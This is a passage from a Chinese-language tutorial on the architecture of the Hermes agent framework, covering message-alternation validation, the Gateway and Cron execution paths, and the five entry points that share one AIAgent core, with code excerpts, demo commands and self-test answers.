_READ_SEARCH_TOOLS = {"read_file", "search_files"}


def _tool_result_observer_fields(tool_name: str, result: Any) -> tuple[str, Optional[str], Optional[str]]:
```

严格交替规则。 教学镜像的 `validate_alternation` 把约束写成可执行校验，规则编号 R1–R6：

- R1：`system` 只能出现一次且必须在最前；

- R2：带 `tool_calls` 的 assistant 之后只能接 tool；纯文本答复之后只能接 user；

- R3：一条 assistant 的每个 tool_call 都被紧随其后的 tool 逐条应答，顺序与 id 一致；

- R4：不允许出现没有对应 tool_call 的孤立 tool 消息；

- R5：不允许连续两条 user，也不允许连续两条纯文本 assistant；

- R6：最后一条必须是 assistant 的纯文本答复，才构成完整回合。

```
# ── mini_hermes/message.py（第 74–95 行，文件共 164 行）
def validate_alternation(messages: list[dict[str, Any]]) -> list[str]:
    """返回违反严格交替规则的错误列表；空列表表示合法。

    规则（来自内部统一消息格式的约束）：
      R1 首条若是 system，只能出现一次且在最前；
      R2 assistant 之后只能接 tool（若它带 tool_calls）或 user（若它是纯文本答复）；
      R3 一条 assistant 的每个 tool_call 都必须被紧随其后的 tool 消息逐条应答，顺序一致；
      R4 不允许出现没有对应 tool_call 的 tool 消息；
      R5 不允许连续两条 user，也不允许连续两条纯文本 assistant；
      R6 最后一条必须是 assistant 的纯文本答复（才是一次完整回合）。
    """
    errors: list[str] = []
    n = len(messages)
    if n == 0:
        return ["messages 为空"]
    if messages[0].get("role") == "system":
        for i in range(1, n):
            if messages[i].get("role") == "system":
                errors.append(f"[{i}] R1 重复的 system 消息")
    elif any(m.get("role") == "system" for m in messages):
        errors.append("[0] R1 system 消息必须位于最前")
```

tool pair 区间。 `tool_pairs` 返回每个“assistant(tool_calls) 下标 → 最后一个对应 tool 下标”的闭区间；第 11 章压缩时摘要边界必须落在这些区间之外，不能把工具调用和它的结果拆开。

```
# ── mini_hermes/message.py（第 149–163 行，文件共 164 行）
def tool_pairs(messages: list[dict[str, Any]]) -> list[tuple[int, int]]:
    """返回每个 (assistant tool_calls 下标, 最后一个对应 tool 下标) 的闭区间，压缩边界不能切进去。"""
    spans: list[tuple[int, int]] = []
    i = 0
    n = len(messages)
    while i < n:
        m = messages[i]
        if m.get("role") == "assistant" and m.get("tool_calls"):
            j = i + 1
            while j < n and messages[j].get("role") == "tool":
                j += 1
            spans.append((i, j - 1))
            i = j
        else:
            i += 1
```

这里的设计代价要说清：严格交替是一种强约束，好处是回放、压缩、轨迹导出都能靠相邻关系配对，不需要额外索引；代价是任何往历史里塞消息的代码（重试、回填、外部注入）都必须先过交替校验，否则就是一条非法会话。

推理内容为什么单列。 `reasoning` 不混进 `content`，是因为不同 provider 对思考链的策略不同：有的端点要求回放时把思考块一起上送，有的只留最终答复；单独成字段后，转换器可以按 provider 决定保留、剥离或转成对应 blocks。真实工程里还有消息规范化与脱敏（`agent/message_sanitization.py`、`agent/vision_message_prep.py`），把多模态内容、空块、敏感信息在进入循环前处理干净；教学镜像只保留了文本与 tool_calls 的最小集合，多模态部分标注为“mini 版简化”。

### 四、动手验证

运行前置课第二个案例：

```
$env:PYTHONIOENCODING='utf-8'
python demos\prelude_message_alternation.py
```

对照 `outputs\expected\prelude_message_alternation.txt`，关键输出如下：

- 合法序列 `system → user → assistant(tool_calls) → tool → assistant`：`- errors: []`。

- 连续两条 user（R5）：`- errors: ['[2] R5 连续两条 user']`。

- tool 顺序与 id 不匹配（R3）：`- errors: ["[3] R3 tool 消息顺序或 id 不匹配：期望 'c1'，得到 'c2'"]`。

- 孤立 tool 消息（R4）：`- errors: ["[2] R4 孤立的 tool 消息（tool_call_id='c9'）"]`。

- 结尾仍是 tool_calls 没有最终答复（R6）：同时报 `R3 结尾仍有未应答的 tool_calls` 与 `R6 最后一条必须是 assistant 的纯文本答复`。

- 推理内容：`- keys: ['content', 'reasoning', 'role']`，`- content: 最终答复`，`- reasoning: 先想一下再答`。

### 五、自测题与答案

1. 一条 assistant 消息里工具调用和推理内容分别放哪里？

答案：工具调用放 `tool_calls`（id + function.name + function.arguments），推理内容放独立 `reasoning` 字段，`content` 只放最终答复文本。依据见 `mini_hermes/message.py` 的 `assistant()` 构造器。

2. R3 与 R4 分别防什么问题？

答案：R3 防 tool 消息顺序错乱或 id 与 tool_call 对不上；R4 防没有对应 tool_call 的孤立 tool 消息。校验实现见 `validate_alternation` 的 `pending` 队列匹配。

3. 为什么压缩边界不能切开 tool pair？

答案：工具调用与结果是配对单元，拆开后一边失去调用上下文、另一边失去结果，摘要无法重建语义；`tool_pairs` 给出闭区间，压缩策略必须在区间外落刀。依据见 `mini_hermes/message.py` 的 `tool_pairs`。

4. 面试追问：内部为什么先收敛成一套 OpenAI 风格消息，再在适配器里转各 provider 格式？

答案：循环、压缩、检索、轨迹等核心逻辑只需面对一种消息模型；新增 provider 只需补一个转换器（如 `anthropic_message_convert.py`、`codex_responses_adapter.py`），不必在核心循环里散落各厂商分支。代价是转换器要处理 thinking blocks、签名、cache_control 落点等厂商差异。

## 0.4 源码地图、Harness 组成总图与五大特色定位

### 一、本章目标与前置

1. 目标 1：把真实落点、`mini_hermes` 模块、主案例三者拼成一张 Harness 组成总图，后续每章都回到这张图定位。

2. 目标 2：在图上画出两条主链路：Gateway 消息链路与 Cron 定时链路。

3. 目标 3：把第 0.1 节预告的五大特色挂到组成图的对应格子上，知道每个特色由哪些组件协作完成。

前置：第 0.1–0.3 节；建议先重读 `docs/outline.md` 的“Harness 组成 → 真实落点 → 教学映射”表。本节不展开新子系统，作用是全局定位。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| Harness 组成 | 一个 agent 框架切分出来的职责格子：入口、循环、消息、记忆、技能、工具、执行、网关、持久化、可观测等 | 本节总图 |
| session key | 一个会话在 Gateway 侧的隔离键：profile + platform + chat_type + chat_id（+ thread） | Gateway 链路 |
| MessageEvent | 平台适配器归一化后的入站消息事件：platform、chat_id、user_id、text、chat_type、thread_id | `mini_hermes/gateway.py` |
| 会话血缘（lineage） | 压缩产生父/子会话，子会话仍可被检索与回溯 | 第 3、11 章 |
| Curator | 定期审查 agent 自写技能的辅助角色：active/stale/archived 状态迁移、合并、归档 | 第 15 章 |
| 执行后端 | 终端命令实际运行的隔离环境：内建 local、Docker、SSH、Daytona、Modal、Vercel Sandbox、device，可经插件目录注册（如 Singularity） | 第 19 章 |

### 三、真实源码逐段讲解

组成总图。 下表把 13 个职责格子对应到真实落点、教学模块与主案例；真实路径以 `docs/source_map.md` 的定位表为准。

| Harness 组成 | 真实落点 | mini_hermes 模块 | 主案例 |
|---|---|---|---|
| 入口 | `cli.py`、`gateway/run.py`、`acp_adapter/`、`batch_runner.py`、API server | `entries.py` | demo_01、05 |
| 核心循环 | `run_agent.py`、`agent/conversation_loop.py`、`agent/turn_*.py` | `loop.py` | demo_06、07 |
| 消息与适配 | 内部 OpenAI 风格消息；三种 API 模式适配器 | `message.py`、`provider.py` | demo_08、09 |
| Prompt 与压缩 | `agent/system_prompt.py`、`prompt_builder.py`、`prompt_caching.py`、`context_compressor.py` | `prompt.py`、`compaction.py` | demo_10、11 |
| 记忆与检索 | `agent/memory_manager.py`、`memory_provider.py`、`plugins/memory/`、`session_search` | `memory.py`、`session.py` | demo_12、13、16 |
| 技能与 Curator | `skills/`、`skill_manage`、`agent/curator.py` | `skills.py`、`curator.py` | demo_14、15 |
| 轨迹 | `agent/trajectory.py`、`batch_runner.py` | `trajectory.py` | demo_17 |
| 工具系统 | `tools/registry.py`、`tools/schemas.py`、`tools/calls.py`、`tools/environments/` | `registry.py`、`execution.py` | demo_18–22 |
| 审批与插件 | `tools/approval.py`、`hermes_cli/plugins.py`、`gateway/hooks.py` | `approval.py`、`plugins.py` | demo_21、04 |
| 子代理 | `tools/delegate_task_tool.py`、`agent/subagents/` | `subagent.py` | demo_23 |
| Gateway 与 Cron | `gateway/`、`plugins/platforms/`、`cron/jobs.py`、`cron/scheduler.py` | `gateway.py`、`cron.py` | demo_02、24 |
| 持久化与画像 | `persistence/sqlite/`、`SOUL.md`、`AGENTS.md`、`.hermes.md` | `session.py`、`persona.py` | demo_03、26 |
| 可观测 | 按职责归并的 8 类回调、usage 统计 | `callbacks.py` | demo_27 |

链路一：Gateway 收到消息 → 授权 → 会话键 → 带历史 AIAgent → 工具循环 → 回传平台。 真实工程 `gateway/run.py` 的 `GatewayRunner` 是这一链路的控制器（继承一组 gateway mixin）；教学镜像 `mini_hermes/gateway.py` 把它收敛成一个类。下面先看真实门面的类声明头部。

```
# ── hermes-agent/gateway/run.py（第 3073–3089 行，文件共 4844 行）
class GatewayRunner(
    GatewayAuthorizationMixin, GatewayKanbanWatchersMixin, GatewaySlashCommandsMixin,
    GatewayVoiceMixin, GatewayAdapterLifecycleMixin, GatewayTopicThreadsMixin, GatewayTurnMixin,
    GatewayShutdownMixin, GatewayBusySessionMixin, GatewayConfigLoadersMixin, GatewayStartupMixin,
    GatewaySessionWatchersMixin, GatewayNotificationsMixin, GatewayInboundMixin, GatewayGoalsMixin,
    GatewayAgentCacheMixin, GatewayRuntimeInitMixin, GatewayProfileReconcileMixin, GatewayPluginRewireMixin):
    """Main gateway controller: manages adapter lifecycles, routes messages to/from the agent."""

    def _adapter_for_source(self, source):
        """The adapter that owns *source* for the session authority (admission checks, canonical
        automation, native route checks, recovery bindings). Main split the old resolver into the
        intake and delivery seams; the authority needs the answering adapter, so this is the
        delivery seam under its historical name."""
        return self._delivery_adapter_for(source)

    # Class-level defaults so partial construction in tests doesn't blow up on attribute access.
    _busy_input_mode: str = "interrupt"
```

教学镜像里，`handle` 方法按顺序完成 hooks、授权、会话键、斜杠命令、互斥锁、取/建 agent、跑一轮、回传与镜像：

```
# ── mini_hermes/gateway.py（第 102–130 行，文件共 184 行）
    def handle(self, ev: MessageEvent) -> GatewayReply:
        self.stats["received"] += 1
        adapter = self.platforms.get(ev.platform)
        if adapter is None:
            return GatewayReply("error", reply=f"未知平台 {ev.platform}")

        # 1) pre_gateway_message hooks：可静默丢弃或改写文本
        for hook in self.hooks:
            verdict = hook(ev)
            if verdict and verdict.get("action") == "drop":
                self.stats["hooked"] += 1
                return GatewayReply("hooked", detail={"by": verdict.get("by", "hook")})
            if verdict and verdict.get("action") == "rewrite":
                ev.text = verdict.get("text", ev.text)

        # 2) 授权：白名单/已配对放行；陌生 DM 走配对握手；陌生群聊直接拒绝
        if not self._is_authorized(ev):
            if ev.chat_type == "dm":
                key = (ev.platform, ev.user_id)
                code = self.pending_pairing.get(key)
                if code is None:
                    code = secrets.token_hex(3).upper()
                    self.pending_pairing[key] = code
                self.stats["pairing"] += 1
                text = f"你是新用户，尚未配对。配对码：{code}（在终端执行 hermes pair {code}）"
                adapter.send(ev.chat_id, text)
                return GatewayReply("pairing", reply=text, detail={"code": code})
            self.stats["denied"] += 1
            return GatewayReply("denied", reply="该群未授权，消息已忽略")
```

整条链路的文字视图：

```
平台适配器接收消息
  → 构造 MessageEvent（platform / chat_id / user_id / text / chat_type / thread_id）
  → pre_gateway_message hooks：drop 丢弃 / rewrite 改写
  → 授权：白名单或已配对放行；陌生 DM 走配对握手；陌生群聊拒绝
  → 解析会话键 session_key（profile + platform + chat_type + chat_id [+ thread]）
  → 会话级互斥锁：同一会话同时只跑一轮，避免历史交错
  → 取/建 AIAgent（按 session_id 从 SQLite 恢复历史）
  → agent.chat(text) 进入核心循环：冻结 prompt → 预检压缩 → 可中断 API 调用
      → 工具回填、并发执行 → 回到循环 → 纯文本答复落盘
  → 适配器回传答复；按 mirror_to 镜像到其他平台
```

链路二：Cron 触发 → 新建无历史 AIAgent → 注入技能 → 执行 → 投递。 定时任务与 Gateway 链路不同：每次触发都是一个全新、无历史的 agent，技能按名字注入，结果投递到任务声明的目标。教学镜像 `CronScheduler.fire` 完成这一链路：

```
# ── mini_hermes/cron.py（第 161–182 行，文件共 190 行）
    def fire(self, job: CronJob, now: float | None = None) -> CronFire:
        now = self.now() if now is None else now
        agent = self.make_agent(job=job)          # 全新 AIAgent：new instance, new session, 无历史
        status = "ok"
        try:
            output = agent.chat(job.prompt)
        except Exception as exc:
            output, status = f"{type(exc).__name__}: {exc}", "error"
        target = job.deliver
        if self.deliver_fn is not None and target != "local":
            self.deliver_fn(target, output)
        self.deliveries.append({"target": target, "text": output})
        job.last_run = now
        job.last_status = status
        job.run_count += 1
        job.next_run = next_run(job.schedule, now)
        self.store.save()
        fire = CronFire(job_id=job.id, name=job.name, fired_at=now, session_id=agent.session_id, status=status,
                        output=output, delivered_to=target, history_len=len(agent.messages),
                        iterations=agent.iteration_budget.used, next_run=job.next_run)
        self.fires.append(fire)
        return fire
```

文字视图：

```
CronScheduler.tick(now)
  → 遍历 jobs.json 中 enabled 且 next_run ≤ now 的任务
  → fire(job)：make_agent(...) 新建一个全新、无历史的 AIAgent（新 session）
  → 按 job.skills 注入技能正文（只读参考块，不进缓存前缀）
  → agent.chat(job.prompt) 跑一次完整回合
  → 结果投递到 job.deliver（local 或 "platform:chat_id"）
  → 更新 last_run / last_status / run_count / next_run，落盘 jobs.json
```

五大特色挂到图上。 回到前言的五个定位，它们在总图上的落点是：

- 学习闭环：落在“记忆与检索 + 技能与 Curator + 轨迹”三格——有界记忆写盘、FTS5 检索、自写技能、Curator 修剪归档、轨迹导出。

- Gateway 常驻：落在“Gateway 与 Cron + 入口”两格——常驻进程托管多平台适配器，同一内核被各入口复用。

- Cron 一等公民：落在“Gateway 与 Cron”格——定时任务是带技能的完整 agent 回合，不是定时 shell。

- 模型中立 + 多执行后端：落在“消息与适配 + 工具系统”两格——三种 API 模式收敛到同一内部消息，七种执行后端可插拔。

- 为长驻与缓存设计：落在“核心循环 + Prompt 与压缩”两格——冻结三层 prompt、有界快照、可中断调用、独立预算、工具对不拆。

后续每章回到这张图定位：先找到该章讲哪个格子，再看它与上下游格子的数据流；第 28 章综合案例会把两条链路和学习闭环串成一条可回放的事件链。

两条链路共享同一个内核。 值得强调的是，Gateway 链路与 Cron 链路只是入口不同：取/建 agent 的方式、会话键与历史恢复（Gateway）、全新无历史会话（Cron）虽有差异，但进入 `agent.chat(...)` 之后面对的是同一个 `AIAgent`、同一套冻结 prompt、同一组工具注册表与同一套交替规则。这也是总图把“核心循环”单列一格的原因：入口可以长驻、可以定时、可以被编辑器调用，循环与消息契约只有一份。第 30 章对照其他 Harness 时，会再用这张图说明编码终端、研究平台与嵌入库各自把哪些格子做了不同取舍。

### 四、动手验证

先看入口与 Gateway 两条链路在案例里的样子：

```
$env:PYTHONIOENCODING='utf-8'
python demos\demo_01_five_entries.py
python demos\demo_02_gateway_routing.py
```

`demo_02` 快照 `outputs\expected\demo_02_gateway_routing.txt` 里可对照本节链路一：白名单 DM 放行后 `- status: reply`，`- session_key: agent:main:telegram:dm:c_100`，`- history_len: 2`；陌生 DM `- 首次 status: pairing`，终端侧 `pair` 确认后才 `- 配对后 status: reply`；陌生群聊 `- status: denied`，`- 群消息未建 agent: True`——授权与配对都拦在模型循环之外。Cron 链路留到第 24 章 `demo_24_cron_job.py` 展开。

### 五、自测题与答案

1. Gateway 链路里，会话键由哪些部分构成？

答案：`profile + platform + chat_type + chat_id`，有 `thread_id` 时追加 `:thread:<id>`；教学镜像 `session_key()` 按此拼装。会话键隔离上下文，同一用户在不同平台、不同线程各算一会话。

2. Cron 触发时为什么要新建无历史的 AIAgent，而不是复用常驻会话？

答案：定时任务是一次独立回合，上下文由任务 prompt 与注入技能决定；复用历史会把上次任务的残留状态带进新回合。新 agent 用新 session，技能走索引/注入，结果投递到任务声明目标。依据见 `mini_hermes/cron.py` 的 `fire`。

3. 五大特色分别挂在哪几个组成格子上？

答案：学习闭环 → 记忆与检索/技能与 Curator/轨迹；Gateway 常驻 → Gateway 与 Cron/入口；Cron 一等公民 → Gateway 与 Cron；模型中立 + 多后端 → 消息与适配/工具系统；长驻与缓存 → 核心循环/Prompt 与压缩。

4. 面试追问：Gateway 的授权、配对、斜杠命令为什么都放在模型循环之外？

答案：这些是平台侧的准入与路由职责，不消耗模型回合；未授权消息进循环既浪费 token 又扩大暴露面。教学镜像里 `_is_authorized`、`pair`、`_handle_command` 都在 `agent.chat(...)` 之前判定，只有放行且非命令的消息才进入核心循环。

# 第一篇 入口、常驻与状态

本篇回答一个前置问题：同一个 agent 内核（`AIAgent`）是怎样被五种交互形态复用的——终端命令行、常驻聊天网关、编辑器协议（ACP）、批量轨迹生成、以及作为 Python 库被直接调用。第 1 章先建立“入口收窄、内核统一”的全局观；第 2、3 章进入常驻网关与 SQLite 持久化，讲清会话键、授权配对、压缩血缘与并发串行化；第 4 章讲 profile 隔离与插件注册面；第 5 章补齐 ACP 协议入口与批量批处理。读完本篇，你应当能在源码层面说清“一条消息从进来到落盘、再到回传”的完整链路，以及这条链路上每一处隔离与并发约束各自防的是什么。

本篇五章按“入口 → 常驻状态 → 隔离与扩展”的顺序展开：第 1 章先把五个入口对齐到同一内核；第 2、3 章是常驻网关与持久化这条主链路，后续第 6 章起的单轮循环、第 12 章起的记忆闭环都挂在这条链路上；第 4 章的 profile 与插件是状态边界与扩展面；第 5 章补齐编辑器协议与批量两条自动化入口。读每一章时都建议对照对应 demo 的快照输出，先认事件与落盘，再回到真实源码看生产工程如何把同一机制做厚；镜像里标注“mini 版简化”的行为，到真实工程里通常对应一整组职责更细的文件。

## 第 1 章 一个 AIAgent，五种入口

这一章对照案例 `demos/demo_01_five_entries.py`（快照 `outputs/expected/demo_01_five_entries.txt`），拆解 CLI、Gateway、ACP、Batch Runner、Python 库五个入口如何共用同一个 `AIAgent` 内核，并核对真实源码 `run_agent.py` 与 `agent/turn_facade.py` 上 `chat()` 与 `run_conversation()` 的返回差异。教学镜像对应 `mini_hermes/entries.py`、`mini_hermes/loop.py`。

### 一、本章目标与前置

1. 说清“入口收窄到统一门面”的架构理由：五种交互形态只在入口点组装 agent、收事件与历史，单轮循环、消息协议、工具注册表、持久化都收敛在 `AIAgent` 内部。

2. 分清两个门面方法的契约：`run_conversation()` 返回结构化结果（含 `final_text`、`session_id`、迭代次数、事件列表等）；`chat()` 是只取最终答复字符串的薄封装。

3. 看清教学镜像里五个入口函数 `run_library / run_cli / run_gateway / run_batch / run_acp` 各自如何构造 agent、如何收集事件与历史，并用 `EntryResult.signature()` 输出可比对的签名。

前置：第零篇已读过 `prelude_frozen_prompt.py` 与 `prelude_message_alternation.py`，知道内部消息是 OpenAI 风格 dict、循环由 `run_conversation` 驱动；需要先浏览 `mini_hermes/loop.py` 中 `AIAgent.__init__` 与 `run_conversation` 的签名。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| AIAgent | 承载单轮循环、历史消息、工具注册表、记忆与持久化的内核对象，是所有入口的共同底座 | 五个入口最终都构造并调用它 |
| 入口点（Entry Point） | 面向某一交互形态的启动路径：CLI 读行、网关收平台事件、ACP 解 JSON-RPC、批处理遍历任务、库被 import | entries.py 五个函数 |
| `run_conversation()` | 跑一轮完整回合并返回结构化 `AgentResult`/dict 的门面方法 | 真实源码 `agent/turn_facade.py` |
| `chat()` | 只返回本轮最终答复字符串的薄封装，内部仍调 `run_conversation` | turn_facade.py 末尾 |
| EntryResult | 教学镜像里把一次入口调用的答复、会话、历史条数、事件、迭代次数打包成可比对结果的数据类 | entries.py L19-L31 |
| 事件骨架（Event Skeleton） | 一轮内部按序产出的 `step → request → api_call → final` 事件序列，用于证明不同入口跑的是同一内核 | demo_01 末尾对照断言 |

### 三、真实源码逐段讲解

结论先行：真实工程的入口数量比五个还多（CLI、Gateway、ACP、cron、子代理、API 库等），但它们共享同一个 `AIAgent` 类；差异只体现在“谁构造它、传哪些回调、消息从哪里来、结果回到哪里去”。 真实 `AIAgent` 不是一个庞大的单体类，而是把能力按职责拆进十余个 mixin，再在 `run_agent.py` 的类声明里线性组合；入口侧拿到的是同一个组合后的对象。

```
# ── hermes-agent/run_agent.py（第 216–237 行，文件共 1645 行）
class AIAgent(
    ClientLifecycleMixin, StreamDeliveryMixin, StatusOutputMixin, ApiRequestHooksMixin, ApiErrorSummaryMixin,
    InterruptControlMixin, TurnExplainersMixin, ActivityTrackingMixin, RateLimitCreditsMixin,
    SessionPersistenceMixin, CompressionFacadeMixin, TurnFacadeMixin, VisionMessagePrepMixin, ReasoningParamsMixin,
):
    """AI Agent with tool calling capabilities."""

    _TOOL_CALL_ARGUMENTS_CORRUPTION_MARKER = (
        "[hermes-agent: tool call arguments were corrupted in this session and "
        "have been dropped to keep the conversation alive. See issue #15236.]"
    )

    @property
    def base_url(self) -> str:
        return self._base_url

    @base_url.setter
    def base_url(self, value: str) -> None:
        self._base_url = value
        self._base_url_lower = value.lower() if value else ""
        self._base_url_hostname = base_url_hostname(value)
```

这段里能看到三件事：第一，`class AIAgent(...)` 继承链挂着 `ClientLifecycleMixin`、`StreamDeliveryMixin`、`InterruptControlMixin`、`SessionPersistenceMixin`、`CompressionFacadeMixin`、`TurnFacadeMixin` 等十余组能力；第二，类 docstring 只有一句 “AI Agent with tool calling capabilities”，真正的行为都在 mixin 与后续 `__init__` 形参里；第三，紧随其后的 `base_url` 属性说明入口关心的连接参数（地址、密钥、模型）也是通过构造期注入，而不是散落在各入口自行解析。这种“mixin 组合 + 构造注入”的写法，本质上就是把内核做成可复用的零件，入口只负责接线。

门面方法在 `TurnFacadeMixin` 上。`run_conversation()` 接收用户消息、可选历史与一批持久化/元数据参数，最终把完整回合的结构化结果交回调用方；`chat()` 则把这层结构化结果再收窄成一个字符串。

```
# ── hermes-agent/agent/turn_facade.py（第 45–58 行，文件共 267 行）
    def run_conversation(
        self, user_message: Any, system_message: str | None=None,
        conversation_history: list[dict[str, Any]] | None=None, task_id: str | None=None,
        stream_callback: Optional[callable]=None, persist_user_message: Optional[Any]=None,
        persist_user_timestamp: Optional[float]=None, persist_user_display_kind: Optional[str]=None,
        persist_user_display_metadata: Optional[dict[str, Any]]=None,
        persist_user_platform_id: Optional[str]=None,
        persist_user_message_uid: Optional[str]=None,
        turn_author: Optional[dict[str, Any]] = None,
        relay_metadata: Optional[dict[str, Any]] = None,
        title_user_message: Optional[str]=None,
        prelude: Optional[Generator]=None,
        *, hold_silence_reply: bool = False,
    ) -> dict[str, Any]:
```

对照真实源码末尾的 `chat()`（L263-L265）：`return self.run_conversation(message, stream_callback=stream_callback)["final_response"]`。也就是说，文档口径常把“调 agent”描述成一句 `chat(msg) → 答复文本`；锁定源码口径是：`chat()` 只是 `run_conversation()` 的字符串投影，真正的回合、持久化、事件与预算都发生在 `run_conversation()` 内部。入口若需要会话 ID、迭代次数、工具结果或事件流，必须直接调 `run_conversation()`，不能走 `chat()`。这也是为什么教学镜像里 `AIAgent.run_conversation()` 返回 `AgentResult`（含 `final_text / session_id / iterations / events / messages`），而 `chat()` 只回 `final_text`（见 `mini_hermes/loop.py` L307-L419、L418-L419）。

教学镜像把五种入口压到一个文件里。下面这段覆盖库入口与 CLI 入口：库入口直接 new 一个 agent 后跑一轮；CLI 入口在同一个 agent 上循环读行，直到 `/exit`，两条路径都把结果收拢进 `EntryResult`。

```
# ── mini_hermes/entries.py（第 35–59 行，文件共 169 行）
def run_library(make_agent: Callable[[], Any], text: str) -> EntryResult:
    agent = make_agent()
    res = agent.run_conversation(text)
    return EntryResult("library", res.final_text, res.session_id, len(agent.messages), res.events, [res.final_text], res.iterations)


# ② CLI：交互式逐行读，/exit 退出；同一个 agent 多轮
def run_cli(make_agent: Callable[[], Any], lines: list[str]) -> EntryResult:
    agent = make_agent()
    outputs: list[str] = []
    all_events: list[dict[str, Any]] = []
    iters = 0
    for line in lines:
        line = line.strip()
        if not line:
            continue
        if line in ("/exit", "/quit"):
            outputs.append("(exit)")
            break
        res = agent.run_conversation(line)
        outputs.append(res.final_text)
        all_events.extend(res.events)
        iters += res.iterations
    final = outputs[-1] if outputs else ""
    return EntryResult("cli", final, agent.session_id, len(agent.messages), all_events, outputs, iters)
```

逐项对照：`run_library` 调 `agent.run_conversation(text)`，从返回值取 `final_text`、`session_id`，历史长度取 `len(agent.messages)`，事件取 `res.events`；`run_cli` 在同一个 agent 上逐行调 `run_conversation`，把每轮 `final_text` 收进 `outputs`，事件累加、迭代次数累加，最后一条 `final` 作为最终答复。`EntryResult.signature()` 把“入口名 + 会话 + 历史条数 + 迭代次数 + 答复前 40 字符”拼成一行签名，正是 demo_01 用来横向比对五个入口的口径——同一个脚本化模型、同一个内核，签名除入口名与会话号外应当一致。

剩下三个入口在 `entries.py` 里的分工同样清楚：`run_gateway` 构造 `GatewayRunner` 投一条 `MessageEvent`，从回传结果与 runner 持有的 agent 取历史与事件（第 2 章展开）；`run_batch` 对任务列表逐条 `make_agent()` 起全新会话，每条一个独立 `EntryResult`（第 5 章展开）；`run_acp` 先走进程内三段 JSON-RPC，再把同样三条请求经 `serve()` 线路层回放一遍（第 5 章展开）。

五个入口在“收事件与历史”上的差异，值得单独摊开看。库入口一次只跑一轮，事件列表就是本轮 `res.events`；CLI 入口在同一 agent 上多轮累加，`all_events` 把每一轮的事件拼接起来，历史长度 `len(agent.messages)` 随轮次增长；Gateway 入口从 runner 缓存的 agent 上取消息历史与事件，回传正文来自适配器 outbox；ACP 入口在服务端按 sessionId 缓存 agent，事件从该 agent 上取；Batch 入口每条任务独立成包，互不拼接。`EntryResult` 把这些差异收进统一字段：`final_text`、`session_id`、`history_len`、`events`、`outputs`、`iterations`、`extra`，签名只取最能区分行为的前 40 字符。这样设计的直接后果是：换入口不需要改内核，新增入口只要在工厂里构造 agent、选一种回调挂载方式、把返回值包成 EntryResult；内核事件骨架（step/request/api_call/final）在所有入口保持一致，排障时可以先用事件序列判断问题出在内核还是入口接线。

对照真实源码还能看到一层容易忽略的分工：`AIAgent.__init__` 接收平台元数据（platform、user_id、chat_id、chat_type、thread_id、gateway_session_key 等），但这些字段只用于持久化与回传，不改变单轮循环；入口决定传哪些元数据，内核决定怎么跑一轮。

为什么这样设计 / 代价是什么： 把入口收窄到统一门面的收益是明显的——单轮循环、压缩、工具并发、持久化、回退链只写一遍，新接一个平台或新写一个批处理脚本不需要复制循环逻辑。代价有两面：一是内核必须提供足够宽的构造面（回调、会话、平台元数据、持久化开关），`__init__` 形参因此膨胀，真实 `run_agent.py` 的构造形参达数十个（其中回调形参 20+ 个，见 `run_agent.py` L253-L266 一带），初学者容易被形参表吓退；二是同步核心（`run_conversation` 是同步调用、内部用后台线程发请求并监听中断）看起来不利于并发，但它反而最利于嵌入——入口侧无论是事件循环、网关线程还是批处理循环，都可以用统一的同步语义调用内核，并发与可中断性由内核内部的线程与 `threading.Event` 承担，而不是把异步语义泄漏到每个入口。这一点在第 6、7 章拆循环时还会回来。

### 四、动手验证

在工程根目录 `D:\日常办公\harness-tutorial\hermes_agent_tutorial` 下执行：

```
python demos\run_all.py --check demo_01
```

也可以直接跑案例：

```
python demos\demo_01_five_entries.py
```

快照 `outputs/expected/demo_01_five_entries.txt` 的关键输出：

```
- signature: library: session=s_<ID> msgs=2 iters=1 out='收到：已记录本周成本数据。'
- status / session_key: {"session_key": "agent:main:telegram:dm:chat_100", "status": "reply"}
- 每个入口都产出相同的事件骨架（step → request → api_call → final）: True
- 库入口历史条数（1 user + 1 assistant）: 2
```

可以核对三点：库入口 `msgs=2`（一条用户消息 + 一条助手答复）；Gateway 入口的会话键带平台与会话类型；五个入口的事件骨架一致，证明它们跑的是同一个内核，而不是各写了一套循环。

### 五、自测题与答案

1. `chat("你好")` 能不能拿到本轮的会话 ID 和工具调用事件？为什么？

答案：不能。`chat()` 内部只取 `run_conversation()` 结果的 `final_response` 字符串（真实源码 `agent/turn_facade.py` L263-L265）；会话 ID、迭代次数、事件列表都在结构化结果里，入口需要这些字段时必须直接调 `run_conversation()`。教学镜像对应 `AIAgent.run_conversation()` 返回 `AgentResult`，`chat()` 只回 `final_text`。

2. 五个入口共用同一个内核，具体有哪些东西被复用了、哪些东西是每个入口各自持有的？

答案：被复用的是单轮循环、消息协议、工具注册表、压缩与持久化逻辑（都在 `AIAgent` 内）；各自持有的是 agent 实例与会话状态——CLI 在同一 agent 上多轮，Batch 每条任务新起 agent，Gateway 按会话键缓存 agent，ACP 按 `sessionId` 缓存 agent。镜像依据见 `mini_hermes/entries.py` 五个入口函数与 `loop.py` 的 `AIAgent` 构造。

3. 真实 `AIAgent` 为什么用十余个 mixin 组合而不是写成一个大类？这种结构读源码时怎么找行为？

答案：mixin 按职责切分生命周期、流式、中断、持久化、压缩、门面等能力，便于独立演进与测试；入口只通过组合后的类使用它。读源码时先看 `run_agent.py` 的类声明继承链定位职责分组，再按 `TurnFacadeMixin` 这类名字到 `agent/` 目录找对应文件，门面方法集中在 `agent/turn_facade.py`。

4. 面试追问：为什么 Hermes 这类长驻 agent 选择“同步核心 + 内部线程”，而不是把整个循环写成 asyncio 协程？这样做对入口层有什么好处？

答案：同步核心让 CLI 读行循环、网关线程、批处理循环都能用统一语义调用 `run_conversation`，不需要每个入口都进入事件循环；可中断性、工具并发由内核内部的后台线程、`threading.Event` 与线程池承担（第 7 章展开）。代价是内核要自己管理线程生命周期与共享状态，入口层则免去了异步胶水代码。镜像依据：`loop.py` 的 `_interruptible_api_call` 在后台线程发请求、主线程轮询中断标志。

5. `EntryResult.signature()` 设计成一行签名，主要解决什么验证问题？

答案：它把“入口名、会话、历史条数、迭代次数、答复前 40 字符”收拢成可逐行比对的字符串，使得快照比对可以横向验证不同入口跑出的是同一内核、同一脚本化答复，而不必逐字段断言。依据见 `entries.py` L30-L31 与 demo_01 末尾的一致性断言。

## 第 2 章 Gateway 消息平台层

